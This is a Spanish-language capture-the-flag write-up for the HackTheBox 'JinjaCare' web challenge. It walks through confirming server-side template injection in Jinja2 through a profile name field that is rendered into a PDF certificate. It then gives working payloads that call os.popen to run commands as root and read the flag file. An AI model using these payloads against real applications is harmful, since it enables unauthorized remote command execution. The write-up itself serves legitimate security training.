+++ 
draft = false
date = 2026-04-01T04:04:12Z
title = "JinjaCare Web Challenge - HackTheBox"
kind = "challenge"
os = "Web"
difficulty = "Very easy"
description = "Writeup del challenge web JinjaCare (HTB, Very easy): Server-Side Template Injection (SSTI) en Jinja2 para leer la flag del sistema."
slug = ""
authors = []
tags = ["SSTI", "Jinja2"]
categories = []
externalLink = ""
series = []
+++

# Introducción

En este writeup detallaremos la solución paso a paso de un desafío de la categoría Web de HackTheBox, cuyo entorno gira en torno a JinjaCare  un portal de registro y descarga de certificados de vacunación.

El objetivo principal de este reto es comprender y explotar una de las vulnerabilidades más críticas en aplicaciones web modernas: el `ServerSide Template Injection (SSTI)`. A lo largo del desafío, veremos cómo una funcionalidad aparentemente inofensiva (la generación de un certificado en PDF que refleja nuestros datos personales) se convierte en un vector de ataque directo cuando los `inputs` del usuario no son sanitizados correctamente por el motor de plantillas de backend.

Como el propio nombre de la aplicación sugiere, nos enfrentaremos al motor de plantillas `jinja2` de Python. Nuestro recorrido abarcará desde la enumeración básica y registro de usuario, hasta la inyección de payloads en nuestro perfil para lograr `Ejecución Remota de Comandos (RCE)` como el usuario `root`, lo que finalmente nos permitirá leer la flag del sistema.

# Solución

Empezamos el desafío con la IP que nos proporciona `HackTheBox`, la cual es `154.57.164.73:31634`.

Al entrar a la IP nos encontramos con la siguiente página web

<img alt="Captura de JinjaCare Web Challenge: Solución" width="1903" height="875" decoding="async" src="/images/Pasted image 20260401003907.png">

En cuanto a lo relevante tenemos un `login`, en el cual nos podemos registrar

<img alt="Captura de JinjaCare Web Challenge: Solución" width="1304" height="704" loading="lazy" decoding="async" src="/images/Pasted image 20260401003940.png">

Nos registramos de la siguiente forma

<img alt="Captura de JinjaCare Web Challenge: Solución" width="534" height="636" loading="lazy" decoding="async" src="/images/Pasted image 20260401004018.png">

Ahora iniciamos sesión, encontrándonos con el siguiente dashboard

<img alt="Captura de JinjaCare Web Challenge: Solución" width="1783" height="409" loading="lazy" decoding="async" src="/images/Pasted image 20260401004059.png">

Si le damos a la opción `Download Certificate`, nos descarga el certificado de vacunación en PDF

<img alt="Captura de JinjaCare Web Challenge: Solución" width="982" height="642" loading="lazy" decoding="async" src="/images/Pasted image 20260401004142.png">

Como dato relevante, vemos que nuestro nombre sale reflejado en el certificado, lo cual permite una vía potencial de realizar un `Server Side Template Injection`

Si vamos al apartado de `Personal Info`, nos dan la opción de modificar el campo de `Full name`

<img alt="Captura de JinjaCare Web Challenge: Solución" width="771" height="578" loading="lazy" decoding="async" src="/images/Pasted image 20260401004317.png">

## Explotando SSTI

Buscando en `PayloadsAllTheThings` (http://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md#jinja2) por payloads de `SSTI` encontramos que hay opciones para `Jinja2`, como la página se llama `JinjaCare` probaremos estos en un principio

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="1104" height="161" loading="lazy" decoding="async" src="/images/Pasted image 20260401004538.png">

Utilizaremos el siguiente payload para nuestro campo de `Full Name`

```bash
{{4*4}}[[5*5]]
```

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="805" height="604" loading="lazy" decoding="async" src="/images/Pasted image 20260401004619.png">

Guardamos y ahora volvemos a descargar el certificado, teniendo como resultado, que la operación `{{4*4}}` se interpretó, mostrándonos el número 16, por tanto nos confirma la vulnerabilidad `SSTI`.

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="979" height="650" loading="lazy" decoding="async" src="/images/Pasted image 20260401004658.png">

Para realizar ejecución remota de comandos tenemos el siguiente payload

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="1073" height="125" loading="lazy" decoding="async" src="/images/Pasted image 20260401004814.png">

Guardamos los cambios igual que antes

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="806" height="601" loading="lazy" decoding="async" src="/images/Pasted image 20260401004848.png">

Y al descargar el certificado, vemos que se ejecuta el comando correctamente, y podemos ver que el usuario el cual ejecuta los comandos es `root`

<img alt="Captura de JinjaCare Web Challenge: Explotando SSTI" width="987" height="668" loading="lazy" decoding="async" src="/images/Pasted image 20260401004931.png">

## Obteniendo la Flag

Sabiendo que ahora podemos ejecutar comandos como el usuario `root`, ahora solo quedaría encontrar la `flag` y leerla, para ello utilizaremos el siguiente comando

```bash
find / -name *flag.txt* 2>/dev/null
```

Incorporado en el payload anterior quedaría así

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('find / -name *flag.txt* 2>/dev/null').read() }}
```

Nos volvemos a cambiar el nombre

<img alt="Captura de JinjaCare Web Challenge: Obteniendo la Flag" width="782" height="569" loading="lazy" decoding="async" src="/images/Pasted image 20260401005140.png">

Descargamos el certificado, y nos muestra que el archivo que necesitamos está en el directorio raíz

<img alt="Captura de JinjaCare Web Challenge: Obteniendo la Flag" width="970" height="657" loading="lazy" decoding="async" src="/images/Pasted image 20260401005204.png">

Por tanto para leerlo solo debemos ocupar el siguiente payload

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag.txt').read() }}
```

<img alt="Captura de JinjaCare Web Challenge: Obteniendo la Flag" width="767" height="573" loading="lazy" decoding="async" src="/images/Pasted image 20260401005246.png">

Descargamos el certificado, y obtenemos la flag, completando el challenge

<img alt="Captura de JinjaCare Web Challenge: Obteniendo la Flag" width="974" height="649" loading="lazy" decoding="async" src="/images/Pasted image 20260401005317.png">
